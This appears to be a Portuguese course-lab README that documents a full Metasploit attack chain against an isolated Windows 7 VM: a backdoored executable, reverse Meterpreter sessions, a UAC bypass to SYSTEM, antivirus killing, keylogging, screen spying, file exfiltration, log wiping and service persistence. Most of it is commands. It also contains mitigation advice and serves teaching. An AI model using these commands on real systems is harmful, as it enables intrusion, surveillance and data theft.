**▶ [Abrir a demonstração ao vivo](https://sgarbii.github.io/Attack-Simulation-Windows7/)**

# Cadeia de Ataque Completa no Windows 7 — Do Backdoor à Persistência

🌐 **Idioma / Language:** **Português** · [English](README.md)

Projeto prático (DIO). Uma única vítima Windows 7 é comprometida de ponta a ponta: criação de um **executável
com backdoor** usando `msfvenom`, entrega do arquivo, captura da sessão **Meterpreter**, **migração** para um
processo estável, **escalonamento de privilégios** até `NT AUTHORITY\SYSTEM`, **extração de dados &
espionagem** e, por fim, instalação de **persistência** para o acesso sobreviver a um reboot — o ciclo de vida
completo de um comprometimento com **Metasploit** e **Meterpreter**.

> ⚠️ **Aviso legal e ético**
> Todos os testes foram feitos em um **laboratório próprio e isolado** (rede host-only), contra uma máquina
> virtual propositalmente desatualizada e sem acesso à internet. Atacar sistemas de terceiros **sem
> autorização por escrito é crime**. Use este material apenas para estudo em ambiente controlado.

---

## Sumário

- [Objetivo](#objetivo)
- [Ambiente do laboratório](#ambiente-do-laboratório)
- [Ferramentas utilizadas](#ferramentas-utilizadas)
- [Etapa 1 — Criação & entrega do backdoor (msfvenom)](#etapa-1--criação--entrega-do-backdoor-msfvenom)
- [Etapa 2 — Captura da sessão & automação do handler](#etapa-2--captura-da-sessão--automação-do-handler)
- [Etapa 3 — Reconhecimento e migração de processo](#etapa-3--reconhecimento-e-migração-de-processo)
- [Etapa 4 — Escalonamento de privilégios (bypass de UAC → SYSTEM)](#etapa-4--escalonamento-de-privilégios-bypass-de-uac--system)
- [Etapa 5 — Extração de dados & espionagem](#etapa-5--extração-de-dados--espionagem)
- [Etapa 6 — Persistência de sessão](#etapa-6--persistência-de-sessão)
- [Medidas de mitigação](#medidas-de-mitigação)
- [Aprendizados](#aprendizados)
- [Referências](#referências)

---

## Objetivo

- Percorrer o **ciclo de vida completo de um ataque** em um único host: gerar um payload, entrar, estabilizar,
  escalar, extrair e manter o acesso.
- Ver como cada peça do Metasploit se encaixa: geração de payload (`msfvenom`), um **listener**
  (`multi/handler`), **exploits locais** (`bypassuac`, `persistence_service`), recursos **nativos** do
  Meterpreter e a **automação por resource script**.
- Fixar a distinção-chave: **módulos de pós-exploração / locais agem sobre uma `SESSION`, não sobre `RHOSTS`**.
- Documentar cada ação e a respectiva mitigação.

> **Os ids de sessão variam a cada execução.** Os ids mostrados abaixo (`1`, `2`, `3`…) vêm do `sessions -l` no
> momento em que cada passo foi executado — sempre confirme o id certo com `sessions -l` antes de agir sobre
> uma sessão.

---

## Ambiente do laboratório

VMs no **VirtualBox**, em **rede somente host (Host-Only)**, isoladas da internet.

| VM | Papel | IP | Observações |
|---|---|---|---|
| **Kali Linux** | Atacante (`LHOST`) | 192.168.56.102 | Cria/serve o payload; roda o Metasploit; recebe todos os callbacks |
| **Windows 7** | Alvo / vítima | 192.168.56.104 | Usuário comum executa o `.exe`; UAC ativo; sem atualizações |

```
Kali Linux (atacante) -- 192.168.56.102
  |
  |-- HTTP (Apache) --------------> entrega o Update.exe para a vítima
  |-- callback reverse_tcp (4444) <--- Windows 7 -- 192.168.56.104 (vítima executa o .exe)
  |-- callback reverse_tcp (2022) <--- sessão elevada / de persistência
```

**Observações da configuração do alvo (Windows 7):** Controle de Conta de Usuário (UAC) habilitado e nenhuma
atualização de segurança instalada — apenas para fins de laboratório; um snapshot limpo foi tirado antes, para
facilitar a restauração.

---

## Ferramentas utilizadas

| Ferramenta | Para que serve |
|---|---|
| **msfvenom** | Gera o `.exe` independente com backdoor (shell reverso Meterpreter) |
| **Apache2** | Servidor web local usado para entregar o `.exe` à vítima |
| **Metasploit Framework / msfconsole** | Listener, exploits locais e módulos post (`-r` roda um resource script) |
| **multi/handler** | Listener genérico que captura a conexão reversa do payload |
| **Meterpreter** | Payload de pós-exploração (recon, migração, espionagem, transferência de arquivos) |
| **exploit/windows/local/bypassuac** | Contorna o UAC para abrir uma sessão de maior integridade |
| **exploit/windows/local/persistence_service** | Instala um serviço persistente que reconecta após reboot |

---

## Etapa 1 — Criação & entrega do backdoor (msfvenom)

**Conceito:** o `msfvenom` gera um **payload** malicioso independente — aqui, um `.exe` do Windows com um
**shell reverso Meterpreter** embutido. Este ataque não depende de nenhuma vulnerabilidade de software: ele se
baseia em **engenharia social**, ou seja, convencer a vítima a baixar e executar o arquivo.

**1. Gerar o executável com backdoor no Kali**
```bash
msfvenom -p windows/meterpreter/reverse_tcp -a x86 --platform windows -f exe LHOST=192.168.56.102 LPORT=4444 -o Update.exe
```

| Flag | Significado |
|---|---|
| `-p` | Payload a embutir (aqui, um shell reverso Meterpreter para Windows) |
| `-a` | Arquitetura do alvo (`x86`, `x64`, …) |
| `--platform` | Plataforma do alvo (`windows`, `linux`, `android`, …) |
| `-f` | Formato de saída (`exe`, `apk`, `elf`, …) |
| `LHOST` / `LPORT` | Endereço e porta do atacante para onde o payload vai se conectar |
| `-o` | Nome do arquivo de saída |

*Variação útil:* `-x <template.exe> -k` embute o payload em um **programa real** usado como isca, mantendo o
original funcionando para a vítima não perceber nada.

**2. Disponibilizar o arquivo para a vítima a partir do Kali**
```bash
service apache2 start        # inicia o servidor web local
cp Update.exe /var/www/html  # coloca o backdoor na raiz web do Apache
cd /var/www/html
ls                           # confirma que o arquivo está sendo servido
```
A vítima (Windows 7) então baixa o `Update.exe` de `http://192.168.56.102/Update.exe`.

---

## Etapa 2 — Captura da sessão & automação do handler

**Conceito:** o `multi/handler` é o **listener** que captura o callback quando a vítima executa o arquivo e
abre a sessão Meterpreter. O payload dentro do `.exe` precisa bater com o payload/`LHOST`/`LPORT` do handler.

**Passo a passo (manual)**
```bash
msfconsole

use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp   # mesmo payload embutido no .exe
set LHOST 192.168.56.102                       # Kali (atacante) — para onde a vítima se conecta
set LPORT 4444                                 # tem que ser igual ao LPORT do msfvenom
exploit -z                                     # começa a escutar; não interage com a sessão ao abrir
```

### Automatizando o handler com um resource script

Em vez de redigitar o handler toda vez, os mesmos comandos foram salvos em um **resource script**
(`meterpreter.rc`) e carregados na abertura.

```bash
nano meterpreter.rc        # cria/edita o arquivo de automação
```
```
# meterpreter.rc
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
exploit -z
```
```bash
msfconsole -r meterpreter.rc   # abre o msfconsole JÁ rodando o script (-r = resource file)
sessions                       # lista as sessões abertas
sessions 1                     # entra na sessão de id 1
```

**Resultado:** assim que a vítima executa o `Update.exe`, ele se conecta de volta ao Kali e uma **sessão
Meterpreter** abre no listener.

*Notas dos comandos:*
- `exploit -z` → sobe o listener mas **não** interage com a sessão ao abrir (deixa em background) — ideal para
  automação. `exploit -j` roda como **job** em segundo plano; combine como `exploit -z -j`.
- `msfconsole -r <arquivo>` → roda um resource script na abertura; o equivalente no console é
  `resource <arquivo>`.
- `set ExitOnSession false` no script mantém o handler escutando por **vários** callbacks.

---

## Etapa 3 — Reconhecimento e migração de processo

**Conceito:** com a sessão aberta, primeiro entenda **onde** você está e deixe a sessão **estável**. Um payload
preso ao `.exe` original morre se o usuário fechar o programa — por isso migre para um processo de longa
duração como o `explorer.exe`.

**Passo a passo**
```bash
sysinfo          # informações do sistema: SO, arquitetura, nome da máquina
getuid           # com qual usuário a sessão está rodando
getpid           # PID do processo em que a sessão está atualmente
ps               # lista os processos (achar um PID estável, ex.: explorer.exe)

migrate 1280     # move a sessão para outro processo (aqui, o explorer.exe)
getpid           # confirma: o PID atual agora é 1280 (explorer)
```

**Resultado:** a sessão passa a rodar **dentro do `explorer.exe`**, sobrevivendo ao fechamento do payload
original e se misturando à atividade normal.

*Notas dos comandos:*
- `ps` → `ps -S explorer.exe` filtra por nome; `ps -U <usuário>` filtra por dono.
- `migrate` → `migrate -N explorer.exe` migra pelo **nome**; `migrate -P <PID>` pelo PID.
- Rode `getuid` de novo depois de qualquer passo de escalonamento para confirmar a mudança.

---

## Etapa 4 — Escalonamento de privilégios (bypass de UAC → SYSTEM)

**Conceito:** a sessão inicial é de um **usuário comum**. Em um Windows 7 com UAC, o `getsystem` sozinho falha
(o token continua filtrado, de usuário comum). A solução é o `exploit/windows/local/bypassuac`, que roda
**sobre uma sessão existente** e abre uma **nova sessão de alta integridade** — o pré-requisito para o
`getsystem` funcionar.

**Confirmar o baixo privilégio primeiro**
```bash
shell            # cai num shell nativo do Windows (cmd.exe)
whoami           # mostra um usuário comum (ex.: win7\user) — NÃO é admin
whoami /priv     # lista os privilégios (limitados) do token atual
# o getsystem aqui NÃO eleva num Windows 7 com UAC
exit             # sai do shell, volta ao Meterpreter
background       # guarda a sessão
sessions         # lista as sessões — anotar o id da sessão de baixo privilégio (1)
```

**Bypass de UAC**
```bash
use exploit/windows/local/bypassuac
show options

set payload windows/meterpreter/reverse_tcp
show targets
set target 0                 # target 0 = a opção padrão (arquitetura)

set LHOST 192.168.56.102     # Kali (atacante)
set LPORT 2022               # uma porta NOVA, diferente do primeiro handler (4444)

set SESSION 1                # a sessão de baixo privilégio a partir da qual escalar
show options                 # revisão final
exploit
background
sessions                     # a nova sessão, de maior integridade, aparece (id 3)
```

**Escalar para SYSTEM**
```bash
sessions -i 3    # entra na nova sessão (elevada)
getuid           # confirma o usuário antes de escalar
getsystem        # personifica a NT AUTHORITY\SYSTEM

shell
whoami           # nt authority\system  <-- controle total
whoami /priv     # agora mostra o conjunto completo de privilégios (sem filtro)
```

**Resultado:** a sessão roda como **`NT AUTHORITY\SYSTEM`** — controle completo do SO.

*Notas dos comandos:*
- Um módulo **local** sempre exige `set SESSION <id>` — age sobre uma sessão, não sobre `RHOSTS`.
- O `LPORT` precisa ser diferente do handler já em uso, senão o novo callback não tem onde cair.
- `getsystem -t 0` tenta **todas** as técnicas internas; `getuid` logo em seguida é a prova de que funcionou.

---

## Etapa 5 — Extração de dados & espionagem

**Conceito:** com controle total, o atacante agora observa o usuário, extrai dados e esconde a atividade. Um
arquivo `teste.txt` foi criado na máquina Windows 7 para fazer o papel do "dado sensível".

**Neutralizar defesas**
```bash
run post/windows/manage/killav     # encerra processos de antivírus conhecidos
```
> `run <módulo>` é atalho para `use` + `run` na sessão atual. É um módulo **antigo** (só AVs legados); EDRs
> modernos costumam resistir — está aqui para mostrar a **intenção**.

**Espionar a tela**
```bash
run vnc          # injeta um servidor VNC em memória e abre um visualizador da tela do alvo
screenshare      # transmite a tela do alvo, mas no NAVEGADOR do atacante (screenshare -h para opções)
# screenshot     # um único PNG estático da área de trabalho, em vez da transmissão ao vivo
```

**Keylogger**
```bash
keyscan_start    # começa a capturar as teclas digitadas
keyscan_dump     # mostra o que o usuário digitou até agora (pode rodar várias vezes)
keyscan_stop     # para a captura
```

**Localizar e transferir arquivos**
```bash
search -d C:/Users -f *.txt                          # lista .txt na pasta Users (-d dir, -f padrão, -r recursivo)

download -h                                          # mostra as opções de download
download C:/Users/Usuario/Documents/teste.txt        # exfiltra o arquivo para o Kali (-r para uma pasta inteira)

upload -h                                            # mostra as opções de upload
upload ./teste_upload.txt C:/Users/Usuario/Documents # planta um arquivo local no alvo (-r para uma pasta)
```

**Apagar rastros**
```bash
clearev          # limpa os logs de eventos Aplicativo, Sistema e Segurança no alvo
```

**Resultado:** processos de AV encerrados, tela ao vivo + teclas capturadas, `teste.txt` exfiltrado e um
arquivo plantado de volta, e os logs de eventos apagados.

*Notas dos comandos:*
- O Meterpreter aceita barras normais nos caminhos (`C:/Users/...`); contrabarras precisam ser escapadas
  (`C:\\Users\\...`).
- O `clearev` limpa os três logs principais de uma vez (sem sub-opções) — e é por si só um evento barulhento
  (Security Event ID `1102`).

---

## Etapa 6 — Persistência de sessão

**Conceito:** uma sessão normal morre quando o processo fecha ou a máquina reinicia. **Persistência** instala
na vítima algo que **reconecta automaticamente**, para o acesso sobreviver a um reinício sem reexplorar a
falha. O `exploit/windows/local/persistence_service` instala um **serviço do Windows** que chama de volta o
atacante; um `multi/handler` no Kali captura essas reconexões.

**Instalar o serviço persistente (a partir da sessão existente)**
```bash
use exploit/windows/local/persistence_service
sessions
set SESSION 2                # a sessão a partir da qual instalar a persistência
show options
set LHOST 192.168.56.102     # Kali (atacante) — para onde vai reconectar
set LPORT 2022               # porta de callback do serviço persistente
exploit
```

**Capturar a reconexão (listener no Kali)**
```bash
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 2022               # tem que ser igual ao LPORT da persistência
run
```

**Resultado:** o serviço persistente foi instalado e reconectou ao handler — reabrindo a sessão
automaticamente, inclusive após um reboot.

*Notas dos comandos:*
- `LHOST` / `LPORT` precisam ser **idênticos** no módulo de persistência e no handler, senão o callback nunca
  cai.
- A persistência **grava em disco** (um serviço + entrada no registro) — diferente do Meterpreter em memória,
  ela deixa rastro forense. No laboratório, restaure o **snapshot** da VM depois para desfazer tudo de forma
  limpa.

---

## Medidas de mitigação

| Etapa / ação | Mitigação |
|---|---|
| `.exe` com backdoor + entrega | Whitelisting de aplicações (AppLocker/WDAC); AV/EDR atualizado; conscientização do usuário; bloquear execução a partir de `Downloads`/`Temp`; inspecionar/limitar downloads HTTP de saída. |
| Captura da sessão (shell reverso) | Filtragem de saída / firewall (bloquear portas de saída inesperadas como a 4444); monitoramento de rede para tráfego de callback. |
| Migração de processo / payload em memória | EDR comportamental (injeção em processos do sistema, filhos incomuns do `explorer.exe`); varredura de memória. |
| Escalonamento / bypass de UAC | UAC no nível mais alto ("Sempre notificar"); não usar a conta do dia a dia como admin local; **patch do SO**; EDR para manipulação de token. |
| `killav` | Habilitar **tamper protection**; alertar quando um serviço de AV parar. |
| Espionagem (VNC / screenshare / keylogger) | Detecção comportamental de EDR; MFA para que a senha capturada sozinha não baste; monitoramento de rede para tráfego de stream. |
| Exfiltração de arquivos (download) | **DLP**; monitorar transferências de saída incomuns; criptografar arquivos sensíveis em repouso. |
| `clearev` (limpar logs) | **Encaminhar logs para fora do host** em tempo real (SIEM/syslog); alertar em eventos de limpeza de log (Security Event ID 1102). |
| Persistência (serviço/registro) | **Auditar serviços, tarefas agendadas e chaves `Run`**; monitoramento de integridade de arquivos; alertar em conexões de saída recorrentes para portas incomuns. |

Fio condutor: **menor privilégio**, **patching**, **EDR com tamper protection**, **filtragem de saída** e
**log centralizado e resistente a adulteração** quebram essa cadeia em vários pontos — porque cada etapa
depende de a vítima executar código não confiável e de controlar (e se esconder de) o host local.

---

## Aprendizados

- Uma intrusão real é uma **cadeia**: gerar payload → entregar → capturar → estabilizar (migrar) → escalar →
  extrair/espionar → esconder → persistir. Cada etapa prepara a próxima.
- **Nenhuma vulnerabilidade foi explorada no ponto de entrada** — tudo começa com **engenharia social** (a
  vítima executando o `Update.exe`), por isso a conscientização do usuário importa tanto quanto o patching.
- **Módulos locais e post agem sobre uma `SESSION`, não sobre `RHOSTS`** — a diferença-chave em relação aos
  exploits remotos.
- **`getsystem` não é mágica:** num host com UAC ele falha contra um token filtrado; primeiro é preciso uma
  sessão de alta integridade (`bypassuac`), e aí ele eleva para SYSTEM.
- **Automação importa:** um resource script (`.rc`) transforma o setup repetitivo do handler em um só comando
  (`msfconsole -r`).
- **Memória vs disco:** a espionagem do Meterpreter roda em memória (difícil para AV de disco), mas a
  **persistência grava em disco** e deixa rastro — justamente onde os defensores olham. **Encobrir rastros é
  barulhento** também: o encaminhamento de logs em tempo real transforma o `clearev` em detecção.

---

## Referências

- [Metasploit – Documentação](https://docs.metasploit.com/)
- [Meterpreter – Básico (Rapid7)](https://docs.rapid7.com/metasploit/meterpreter-basics/)
- [Metasploit – Resource Scripts](https://docs.metasploit.com/docs/using-metasploit/basics/running-resource-scripts.html)
- [Microsoft – Como o Controle de Conta de Usuário funciona](https://learn.microsoft.com/pt-br/windows/security/application-security/application-control/user-account-control/how-it-works)
- [MITRE ATT&CK – Indicator Removal: Clear Windows Event Logs (T1070.001)](https://attack.mitre.org/techniques/T1070/001/)
- [Kali Linux – Site Oficial](https://www.kali.org/)
